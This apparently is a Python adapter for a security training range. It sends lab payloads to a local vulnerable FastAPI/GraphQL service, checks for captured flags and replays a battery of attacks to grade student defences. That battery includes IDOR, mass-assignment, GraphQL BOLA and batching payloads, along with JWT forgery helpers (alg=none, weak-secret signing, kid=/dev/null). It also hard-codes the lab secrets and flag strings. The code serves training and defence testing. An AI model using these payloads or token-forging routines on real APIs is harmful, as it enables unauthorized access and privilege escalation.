"""Engine 2 target adapter for the isolated Modern REST & GraphQL FastAPI range (:8082)."""

from __future__ import annotations

import base64
import hashlib
import hmac
import json
import os
import re
import threading
import time
from functools import lru_cache
from pathlib import Path
from typing import Any, Dict, List, Optional, Tuple
from urllib.parse import parse_qs

import httpx
from fastapi import HTTPException

from .. import dvwa as _dvwa
from .slot_limiter import acquire_range_slot
from .types import TargetCapabilities

MODERN_RANGE_BASE_URL = os.getenv("MODERN_RANGE_BASE_URL", "http://127.0.0.1:8082").rstrip("/")
MODERN_TIMEOUT = float(os.getenv("MODERN_TIMEOUT", "6.0"))
MAX_RESPONSE_BYTES = 262_144

VALID_MODERN_MODULES = frozenset(
    {
        "idor_bola",
        "jwt_auth",
        "mass_assign",
        "gql_introspect_idor",
        "gql_batch_auth",
    }
)
VALID_LEVELS = ("low", "medium", "high", "impossible")
_VALID_METHODS = frozenset({"GET", "POST", "PUT", "PATCH"})
_ALLOWED_MODERN_HEADERS = frozenset({"Authorization", "Content-Type", "X-Forwarded-For"})
_MODERN_REF_RE = re.compile(r"^modern/([a-z0-9_]+)/", re.IGNORECASE)

REPO_ROOT = Path(__file__).resolve().parents[2]
HANDLERS_ROOT = (REPO_ROOT / "targets" / "modern_range" / "handlers").resolve()

# Toy lab constants mirroring targets/modern_range/fixtures.py (completely separate from CyberForge JWT_SECRET).
_TOY_LAB_STRONG_SECRET = "cyberforge-toy-lab-v1-key-not-prod-8841"
_TOY_LAB_WEAK_SECRET = "changeme"
_TOY_LAB_ISSUER = "cyberforge-idp"

_HEALTH_CACHE_TTL = 8.0
_HEALTH_CACHE_LOCK = threading.Lock()
_HEALTH_FETCH_LOCK = threading.Lock()
_HEALTH_CACHE: Optional[Tuple[float, Dict[str, Any]]] = None


def _modern_base_url() -> str:
    return os.getenv("MODERN_RANGE_BASE_URL", MODERN_RANGE_BASE_URL).rstrip("/")


def clear_modern_health_cache() -> None:
    """Clear cached Modern Range health payload (for tests)."""
    global _HEALTH_CACHE
    with _HEALTH_CACHE_LOCK:
        _HEALTH_CACHE = None


def _b64url_encode(raw: bytes) -> str:
    return base64.urlsafe_b64encode(raw).decode("ascii").rstrip("=")


def _sign_alg_none_jwt(payload: dict) -> str:
    hdr = _b64url_encode(json.dumps({"alg": "none", "typ": "JWT"}, separators=(",", ":")).encode("utf-8"))
    body = _b64url_encode(json.dumps(payload, separators=(",", ":")).encode("utf-8"))
    return f"{hdr}.{body}."


def _sign_hs256_jwt(payload: dict, secret: str, header_extra: Optional[dict] = None) -> str:
    header: dict[str, Any] = {"alg": "HS256", "typ": "JWT"}
    if header_extra:
        header.update(header_extra)
    hdr = _b64url_encode(json.dumps(header, separators=(",", ":")).encode("utf-8"))
    body = _b64url_encode(json.dumps(payload, separators=(",", ":")).encode("utf-8"))
    signing_input = f"{hdr}.{body}"
    sig = hmac.new(secret.encode("utf-8"), signing_input.encode("ascii"), hashlib.sha256).digest()
    return f"{signing_input}.{_b64url_encode(sig)}"


def mint_member_token(tier: str = "high") -> str:
    """Mint a valid non-admin member JWT matching the requested modern/jwt_auth tier."""
    now = int(time.time())
    claims = {
        "sub": "101",
        "username": "trainee",
        "role": "member",
        "tenant": "acme",
        "iss": _TOY_LAB_ISSUER,
        "iat": now,
        "exp": now + 3600,
    }
    secret = _TOY_LAB_WEAK_SECRET if tier == "medium" else _TOY_LAB_STRONG_SECRET
    return _sign_hs256_jwt(claims, secret, header_extra={"kid": "v1"})


def _resolve_handler_path(module_key: str, level: str) -> Path:
    if module_key not in VALID_MODERN_MODULES or level not in VALID_LEVELS:
        raise ValueError("Invalid modern module or tier")
    candidate = (HANDLERS_ROOT / module_key / f"{level}.py").resolve()
    if not candidate.is_relative_to(HANDLERS_ROOT):
        raise ValueError("Handler path escapes HANDLERS_ROOT")
    return candidate


@lru_cache(maxsize=32)
def _read_handler_source(module_key: str, level: str) -> Optional[str]:
    if module_key not in VALID_MODERN_MODULES or level not in VALID_LEVELS:
        return None
    target_path = _resolve_handler_path(module_key, level)
    if not target_path.is_file():
        return None
    return target_path.read_text(encoding="utf-8")


def _safe_resp_bytes_text(resp: httpx.Response) -> Tuple[str, int]:
    content = getattr(resp, "content", None)
    if isinstance(content, (bytes, bytearray)):
        raw_len = len(content)
        bounded = bytes(content[:MAX_RESPONSE_BYTES])
        encoding = getattr(resp, "encoding", None) or "utf-8"
        return bounded.decode(encoding, errors="replace"), raw_len
    text = getattr(resp, "text", "") or ""
    encoded = text.encode("utf-8", errors="replace")
    return text[:MAX_RESPONSE_BYTES], len(encoded)


def _validate_modern_header_value(val: str, label: str) -> str:
    s = (val or "").strip()
    if any(ch in s for ch in ("\r", "\n", "\x00")):
        raise ValueError(f"CR/LF/NUL characters are forbidden in {label}")
    if not all(32 <= ord(ch) <= 126 for ch in s):
        raise ValueError(f"Non-ASCII or control characters are forbidden in {label}")
    if len(s) > 512:
        raise ValueError(f"{label} must be at most 512 characters")
    return s


def _sanitize_modern_headers(request_overrides: Optional[dict]) -> Dict[str, str]:
    if not request_overrides:
        return {}
    raw_headers = request_overrides.get("headers") or {}
    if not isinstance(raw_headers, dict):
        return {}
    canonical = {h.lower(): h for h in _ALLOWED_MODERN_HEADERS}
    cleaned: Dict[str, str] = {}
    for k, v in list(raw_headers.items())[:8]:
        if v is None:
            continue
        canon = canonical.get(str(k).strip().lower())
        if not canon:
            continue
        val = _validate_modern_header_value(str(v), f"header:{canon}")
        if val:
            cleaned[canon] = val
    return cleaned


def _build_wire_trace(
    resp: httpx.Response,
    req_method: str,
    req_url: str,
    req_headers: Dict[str, str],
    req_body_preview: str,
    safe_text: str,
    body_bytes: int,
    latency_ms: float,
) -> dict:
    masked_headers: Dict[str, str] = {}
    for k, v in req_headers.items():
        if k.lower() == "authorization":
            masked_headers[k] = "Bearer [redacted]" if v.lower().startswith("bearer ") else "[redacted]"
        else:
            masked_headers[k] = v[:180]
    resp_headers: Dict[str, str] = {}
    for key in ("content-type", "cache-control", "location", "server"):
        val = resp.headers.get(key)
        if val:
            resp_headers[key] = val[:240]
    return {
        "request_method": req_method,
        "request_url": req_url,
        "request_headers": masked_headers,
        "request_body_preview": (req_body_preview or "")[:240],
        "response_status": resp.status_code,
        "status_code": resp.status_code,
        "body_bytes": body_bytes,
        "response_headers": resp_headers,
        "set_cookies": [],
        "body_snippet": safe_text[:600],
        "latency_ms": round(latency_ms, 1),
    }


def _detect_modern_win(module_key: str, status_code: int, resp_json: Any) -> Tuple[bool, str]:
    if status_code != 200 or not isinstance(resp_json, dict):
        return False, ""
    if module_key == "idor_bola":
        inv = resp_json.get("invoice")
        if isinstance(inv, dict) and (inv.get("secret_note") == "GLOBEX-WIRE-9942" or inv.get("tenant") == "globex"):
            return True, "GLOBEX-WIRE-9942"
        related = resp_json.get("related") or []
        if isinstance(related, list):
            for item in related:
                if isinstance(item, dict) and (item.get("secret_note") == "GLOBEX-WIRE-9942" or item.get("tenant") == "globex"):
                    return True, "GLOBEX-WIRE-9942"
        return False, ""
    if module_key == "jwt_auth":
        if resp_json.get("flag") == "MODERN-JWT-ADMIN-OK":
            return True, "MODERN-JWT-ADMIN-OK"
        return False, ""
    if module_key == "mass_assign":
        if resp_json.get("status") == "MASS-ASSIGN-PRIV-ESC":
            return True, "MASS-ASSIGN-PRIV-ESC"
        return False, ""
    if module_key == "gql_introspect_idor":
        data = resp_json.get("data")
        if data is not None:
            serialized = json.dumps(data)
            if "AUDIT-INTERNAL-GLOBEX-881" in serialized:
                return True, "AUDIT-INTERNAL-GLOBEX-881"
            if "gk_live_globex_9942" in serialized:
                return True, "gk_live_globex_9942"
        return False, ""
    if module_key == "gql_batch_auth":
        ext = resp_json.get("extensions")
        if isinstance(ext, dict) and ext.get("status") in {"GQL-BATCH-BYPASS-OK", "GQL-DEPTH-EXHAUST-OK"}:
            return True, str(ext["status"])
        return False, ""
    return False, ""


def _build_modern_request(
    module_key: str,
    payload: str,
    overrides: Optional[dict],
) -> Tuple[str, Dict[str, str], Optional[bytes], Dict[str, str], str]:
    """Translate workbench payload + overrides into sanitized HTTP method, query, raw JSON body, headers, preview."""
    raw_method = str((overrides or {}).get("method") or "").strip().upper()
    headers = _sanitize_modern_headers(overrides)
    trimmed = (payload or "").strip()
    query_params: Dict[str, str] = {}
    body_obj: Any = None
    raw_body_bytes: Optional[bytes] = None

    if module_key == "idor_bola":
        parsed_json = None
        if trimmed.startswith("{"):
            try:
                parsed_json = json.loads(trimmed)
            except json.JSONDecodeError:
                parsed_json = None
        if isinstance(parsed_json, dict):
            method = raw_method if raw_method in _VALID_METHODS else "POST"
            if method == "GET" and all(isinstance(v, (str, int, float, bool)) for v in parsed_json.values()):
                query_params = {str(k): str(v) for k, v in parsed_json.items()}
            else:
                if method == "GET":
                    method = "POST"
                body_obj = parsed_json
        else:
            method = raw_method if raw_method in _VALID_METHODS else "GET"
            if "=" in trimmed:
                qs = parse_qs(trimmed.lstrip("?"), keep_blank_values=False)
                query_params = {k: v[0] for k, v in qs.items() if v}
            elif trimmed.lstrip("-").isdigit():
                query_params = {"invoice_id": trimmed}
            elif trimmed:
                query_params = {"ref": trimmed}
    elif module_key == "jwt_auth":
        method = raw_method if raw_method in _VALID_METHODS else "GET"
        if trimmed.lower().startswith("bearer "):
            headers["Authorization"] = _validate_modern_header_value(trimmed, "Authorization")
        elif trimmed.count(".") == 2 and not any(ch.isspace() for ch in trimmed):
            headers["Authorization"] = _validate_modern_header_value(f"Bearer {trimmed}", "Authorization")
        elif trimmed.startswith("{"):
            try:
                parsed_json = json.loads(trimmed)
            except json.JSONDecodeError:
                parsed_json = None
            if isinstance(parsed_json, dict):
                if isinstance(parsed_json.get("token"), str) and parsed_json["token"].strip():
                    headers["Authorization"] = _validate_modern_header_value(
                        f"Bearer {parsed_json['token'].strip()}",
                        "Authorization",
                    )
                if parsed_json:
                    body_obj = parsed_json
                    if method == "GET":
                        method = "POST"
    elif module_key == "mass_assign":
        method = raw_method if raw_method in _VALID_METHODS else "PATCH"
        if method == "GET":
            method = "PATCH"
        try:
            parsed_json = json.loads(trimmed) if trimmed else {}
        except json.JSONDecodeError:
            parsed_json = None
        if parsed_json is not None:
            body_obj = parsed_json
        else:
            raw_body_bytes = trimmed.encode("utf-8")
            headers.setdefault("Content-Type", "application/json")
    else:
        # GraphQL modules: support JSON {"query": ...}, JSON list batch, or raw GraphQL query text.
        method = raw_method if raw_method in _VALID_METHODS else "POST"
        if method == "GET":
            method = "POST"
        parsed_json = None
        if trimmed.startswith(("{", "[")):
            try:
                parsed_json = json.loads(trimmed)
            except json.JSONDecodeError:
                parsed_json = None
        if isinstance(parsed_json, (dict, list)):
            body_obj = parsed_json
        else:
            body_obj = {"query": payload}

    if body_obj is not None:
        raw_body_bytes = json.dumps(body_obj, separators=(",", ":")).encode("utf-8")
        headers.setdefault("Content-Type", "application/json")

    for qk, qv in query_params.items():
        _dvwa._validate_no_crlf(str(qk), "query_param")
        _dvwa._validate_no_crlf(str(qv), "query_param")

    preview = raw_body_bytes.decode("utf-8", errors="replace")[:240] if raw_body_bytes else json.dumps(query_params)[:240]
    return method, query_params, raw_body_bytes, headers, preview


MODERN_DEFENSE_REPLAY_BATTERY: Dict[str, List[dict]] = {
    "idor_bola": [
        {"id": "low_baseline", "label": "Low · Direct Integer IDOR", "payload": '{"invoice_id": 102}', "method": "POST"},
        {"id": "medium_bypass", "label": "Medium · Opaque Base64 Ref IDOR", "payload": '{"ref": "aW52OjEwMg=="}', "method": "POST"},
        {"id": "high_evasion", "label": "High · Nested Bulk Expansion IDOR", "payload": '{"invoice_id": 101, "include_related_ids": [102]}', "method": "POST"},
    ],
    "mass_assign": [
        {"id": "low_baseline", "label": "Low · Direct Role Over-Posting", "payload": '{"role": "admin"}', "method": "PATCH"},
        {"id": "medium_bypass", "label": "Medium · Denylist Bypass (tier/permissions)", "payload": '{"tier": "enterprise", "permissions": ["admin:write"]}', "method": "PATCH"},
        {"id": "high_evasion", "label": "High · Nested Flags Privilege Escalation", "payload": '{"flags": {"is_admin": true}}', "method": "PATCH"},
    ],
    "gql_introspect_idor": [
        {"id": "low_baseline", "label": "Low · Hidden internalAuditNotes Query", "payload": '{"query": "{ internalAuditNotes(orgId: \\"globex\\") { secretNote } }"}', "method": "POST"},
        {"id": "medium_bypass", "label": "Medium · Root Resolver user(id) BOLA", "payload": '{"query": "{ user(id: 102) { secretApiKey } }"}', "method": "POST"},
        {"id": "high_evasion", "label": "High · Nested Edge relatedOrg Leakage", "payload": '{"query": "{ order(id: 101) { relatedOrg { adminAuditNote } } }"}', "method": "POST"},
    ],
    "gql_batch_auth": [
        {
            "id": "low_baseline",
            "label": "Low · Single-Query Alias Batching (5x)",
            "payload": '{"query": "{ a1: verifyPin(pin: \\"0001\\") { ok } a2: verifyPin(pin: \\"0002\\") { ok } a3: verifyPin(pin: \\"0003\\") { ok } a4: verifyPin(pin: \\"0004\\") { ok } a5: verifyPin(pin: \\"0005\\") { ok } }"}',
            "method": "POST",
        },
        {
            "id": "medium_bypass",
            "label": "Medium · JSON Array Batching (5x)",
            "payload": json.dumps([{"query": '{ verifyPin(pin: "0001") { ok } }'} for _ in range(5)]),
            "method": "POST",
        },
        {
            "id": "high_evasion",
            "label": "High · Deep Recursive Manager Traversal (depth=5)",
            "payload": '{"query": "{ user { manager { manager { manager { manager { username } } } } } }"}',
            "method": "POST",
        },
    ],
}


def _get_defense_battery(module_key: str) -> List[dict]:
    if module_key == "jwt_auth":
        now = int(time.time())
        admin_claims = {
            "sub": "101",
            "username": "trainee",
            "role": "admin",
            "iss": _TOY_LAB_ISSUER,
            "iat": now,
            "exp": now + 3600,
        }
        return [
            {"id": "low_baseline", "label": "Low · Unsigned alg=none Admin JWT", "payload": _sign_alg_none_jwt(admin_claims), "method": "GET"},
            {"id": "medium_bypass", "label": "Medium · Weak Dictionary Secret Forge", "payload": _sign_hs256_jwt(admin_claims, _TOY_LAB_WEAK_SECRET, {"kid": "v1"}), "method": "GET"},
            {"id": "high_evasion", "label": "High · kid=/dev/null Empty-Key Confusion", "payload": _sign_hs256_jwt(admin_claims, "", {"kid": "/dev/null"}), "method": "GET"},
        ]
    return list(MODERN_DEFENSE_REPLAY_BATTERY.get(module_key, []))


def _build_legitimate_probe(module_key: str, level: str) -> dict:
    if module_key == "idor_bola":
        if level == "medium":
            return {"payload": "ref=aW52OjEwMQ==", "overrides": {"method": "GET"}}
        return {"payload": "invoice_id=101", "overrides": {"method": "GET"}}
    if module_key == "jwt_auth":
        return {"payload": "{}", "overrides": {"method": "GET", "headers": {"Authorization": f"Bearer {mint_member_token(level)}"}}}
    if module_key == "mass_assign":
        return {"payload": '{"display_name": "Alex", "bio": "AppSec trainee"}', "overrides": {"method": "PATCH"}}
    if module_key == "gql_introspect_idor":
        return {"payload": '{"query": "{ user(id: 101) { username } }"}', "overrides": {"method": "POST"}}
    return {"payload": '{"query": "{ verifyPin(pin: \\"1001\\") { ok } }"}', "overrides": {"method": "POST"}}


class ModernRangeAdapter:
    """Engine 2 TargetAdapter communicating over HTTP with isolated cf-modern-range (:8082)."""

    engine_id = "modern"
    capabilities = TargetCapabilities(
        supports_tiers=True,
        supports_source_diff=True,
        supports_defense_replay=True,
    )

    def resolve_module(self, target_ref: Optional[str]) -> Optional[str]:
        if not target_ref:
            return None
        match = _MODERN_REF_RE.match(target_ref.strip())
        if not match:
            return None
        mod = match.group(1).lower()
        return mod if mod in VALID_MODERN_MODULES else None

    def fetch_source(self, module_key: str, level: str) -> Optional[str]:
        return _read_handler_source((module_key or "").strip().lower(), (level or "").strip().lower())

    def fetch_all_sources(self, module_key: str) -> Dict[str, str]:
        mod = (module_key or "").strip().lower()
        if mod not in VALID_MODERN_MODULES:
            return {}
        out: Dict[str, str] = {}
        for tier in VALID_LEVELS:
            src = _read_handler_source(mod, tier)
            if src is not None:
                out[tier] = src
        return out

    def acquire_slot(self, user_key: str):
        return acquire_range_slot(user_key)

    def health(self, force: bool = False) -> dict:
        global _HEALTH_CACHE
        base_url = _modern_base_url()
        now = time.monotonic()
        if not force:
            with _HEALTH_CACHE_LOCK:
                if _HEALTH_CACHE is not None:
                    cached_at, cached_payload = _HEALTH_CACHE
                    age = now - cached_at
                    if age < _HEALTH_CACHE_TTL:
                        return {**cached_payload, "cached": True, "cache_age_seconds": max(0, int(age))}

        with _HEALTH_FETCH_LOCK:
            now = time.monotonic()
            if not force:
                with _HEALTH_CACHE_LOCK:
                    if _HEALTH_CACHE is not None:
                        cached_at, cached_payload = _HEALTH_CACHE
                        age = now - cached_at
                        if age < _HEALTH_CACHE_TTL:
                            return {**cached_payload, "cached": True, "cache_age_seconds": max(0, int(age))}

            payload = self._probe_health_live(base_url)
            with _HEALTH_CACHE_LOCK:
                _HEALTH_CACHE = (time.monotonic(), payload)
            return {**payload, "cached": False, "cache_age_seconds": 0}

    def _probe_health_live(self, base_url: str) -> dict:
        try:
            with httpx.Client(base_url=base_url, follow_redirects=False, timeout=2.5) as client:
                resp = client.get("/health")
                if resp.status_code == 200:
                    data = resp.json()
                    if isinstance(data, dict) and data.get("status") == "ok":
                        return {
                            "status": "ok",
                            "reachable": True,
                            "initialized": True,
                            "base_url": base_url,
                        }
        except Exception:
            pass
        return {
            "status": "offline",
            "reachable": False,
            "initialized": False,
            "base_url": base_url,
        }

    def _execute(
        self,
        module_key: str,
        payload: str,
        level: str,
        request_overrides: Optional[dict] = None,
    ) -> Optional[object]:
        if "\x00" in (payload or ""):
            raise ValueError("NUL character is forbidden in payload_used")
        _dvwa._validate_no_crlf(level or "low", "target_security_level")
        norm_level = (level or "low").strip().lower()
        if norm_level not in VALID_LEVELS:
            norm_level = "low"

        method, query_params, raw_body, headers, preview = _build_modern_request(
            module_key,
            payload,
            request_overrides,
        )
        base_url = _modern_base_url()
        endpoint = f"/modern/{module_key}/{norm_level}"
        t0 = time.perf_counter()
        try:
            with httpx.Client(base_url=base_url, timeout=MODERN_TIMEOUT, follow_redirects=False) as client:
                resp = client.request(
                    method,
                    endpoint,
                    params=query_params or None,
                    content=raw_body,
                    headers=headers,
                )
        except ValueError:
            raise
        except HTTPException:
            raise
        except Exception:
            return None

        latency_ms = (time.perf_counter() - t0) * 1000.0
        safe_text, body_bytes = _safe_resp_bytes_text(resp)
        try:
            resp_json = json.loads(safe_text) if safe_text.strip() else {}
        except json.JSONDecodeError:
            resp_json = {}

        matched, marker = _detect_modern_win(module_key, resp.status_code, resp_json)
        if matched:
            evidence = f"Exploit verified ({marker}) on {module_key}/{norm_level} (HTTP {resp.status_code})."
        elif isinstance(resp_json, dict) and resp_json.get("error"):
            evidence = f"HTTP {resp.status_code}: {str(resp_json['error'])[:200]}"
        elif isinstance(resp_json, dict) and isinstance(resp_json.get("errors"), list) and resp_json["errors"]:
            first_err = resp_json["errors"][0]
            msg = first_err.get("message") if isinstance(first_err, dict) else str(first_err)
            evidence = f"HTTP {resp.status_code}: {str(msg)[:200]}"
        elif module_key == "gql_introspect_idor" and isinstance(resp_json, dict) and "__schema" in json.dumps(resp_json):
            evidence = "HTTP 200: GraphQL __schema introspection returned query fields — inspect hidden queries next."
        else:
            evidence = f"HTTP {resp.status_code} returned on {module_key}/{norm_level} without privileged disclosure."

        req_url = f"{base_url}{endpoint}"
        if query_params:
            req_url = str(resp.request.url) if getattr(resp, "request", None) is not None else req_url
        wire_trace = _build_wire_trace(
            resp,
            req_method=method,
            req_url=req_url,
            req_headers=headers,
            req_body_preview=preview,
            safe_text=safe_text,
            body_bytes=body_bytes,
            latency_ms=latency_ms,
        )
        return _dvwa.DvwaCheckResult(
            matched=matched,
            verification_mode="modern_live",
            http_status=resp.status_code,
            security_level=norm_level,
            evidence=evidence,
            wire_trace=wire_trace,
        )

    def verify_attack(
        self,
        challenge,
        payload: str,
        level: str = "low",
        request_overrides: Optional[dict] = None,
    ) -> Optional[object]:
        module_key = self.resolve_module(getattr(challenge, "dvwa_page_ref", ""))
        if not module_key:
            return None
        norm_level = (level or "low").strip().lower()
        if norm_level == "impossible":
            norm_level = "high"
        return self._execute(module_key, payload, norm_level, request_overrides=request_overrides)

    def verify_defense(
        self,
        challenge,
        level: str,
        cohort_payloads: Optional[List[str]] = None,
    ) -> Tuple[Optional[object], Optional[dict], List[dict]]:
        _dvwa._validate_no_crlf(level or "low", "security_level_applied")
        module_key = self.resolve_module(getattr(challenge, "dvwa_page_ref", ""))
        if not module_key:
            return None, None, []
        norm_level = (level or "low").strip().lower()
        if norm_level not in VALID_LEVELS:
            norm_level = "low"

        battery = _get_defense_battery(module_key)
        if not battery:
            return None, None, []

        before_vec = battery[0]
        before_res = self._execute(
            module_key,
            before_vec["payload"],
            "low",
            request_overrides={"method": before_vec.get("method")},
        )
        if before_res is None:
            return None, None, []

        seen_payloads = {item["payload"] for item in battery}
        for idx, c_payload in enumerate((cohort_payloads or [])[:5]):
            cp = (c_payload or "").strip()
            if not cp or cp in seen_payloads or "\x00" in cp:
                continue
            seen_payloads.add(cp)
            battery.append(
                {
                    "id": f"cohort_red_{idx + 1}",
                    "label": f"Live Cohort Exploit #{idx + 1}",
                    "payload": cp,
                    "is_cohort": True,
                }
            )

        replay_matrix: List[dict] = []
        first_result: Optional[object] = None
        first_breach: Optional[object] = None

        for vec in battery:
            overrides = {"method": vec.get("method")} if vec.get("method") else None
            try:
                vec_res = self._execute(module_key, vec["payload"], norm_level, request_overrides=overrides)
            except ValueError:
                if vec.get("is_cohort"):
                    continue
                raise
            if vec_res is None:
                return None, None, []
            if first_result is None:
                first_result = vec_res
            if vec_res.matched and first_breach is None:
                first_breach = vec_res
            replay_matrix.append(
                {
                    "id": vec["id"],
                    "label": vec["label"],
                    "exploited": bool(vec_res.matched),
                    "http_status": vec_res.http_status,
                    "evidence": vec_res.evidence,
                }
            )

        leg_probe = _build_legitimate_probe(module_key, norm_level)
        leg_res = self._execute(
            module_key,
            leg_probe["payload"],
            norm_level,
            request_overrides=leg_probe["overrides"],
        )
        if leg_res is None:
            return None, None, []
        leg_ok = leg_res.http_status == 200 and not leg_res.matched
        replay_matrix.append(
            {
                "id": "legitimate_check",
                "label": "Legitimate Caller Functionality Check",
                "exploited": not leg_ok,
                "http_status": leg_res.http_status,
                "evidence": (
                    f"Benign caller workflow succeeded (HTTP {leg_res.http_status})."
                    if leg_ok
                    else f"Legitimate caller workflow broken or leaked (HTTP {leg_res.http_status})."
                ),
            }
        )

        any_breached = any(row["exploited"] for row in replay_matrix)
        breached_labels = [row["label"] for row in replay_matrix if row["exploited"]]
        primary = first_breach or first_result
        aggregate_evidence = (
            f"Breached on '{norm_level}' tier by: {', '.join(breached_labels[:3])}."
            if any_breached
            else f"Blocked all {len(replay_matrix) - 1} attack vector(s) while preserving legitimate 200 traffic."
        )
        after_res = _dvwa.DvwaCheckResult(
            matched=any_breached,
            verification_mode="modern_live",
            http_status=primary.http_status if primary else 200,
            security_level=norm_level,
            evidence=aggregate_evidence,
            wire_trace=primary.wire_trace if primary else None,
        )
        baseline_before = {
            "exploited": before_res.matched,
            "http_status": before_res.http_status,
            "evidence": before_res.evidence,
        }
        return after_res, baseline_before, replay_matrix
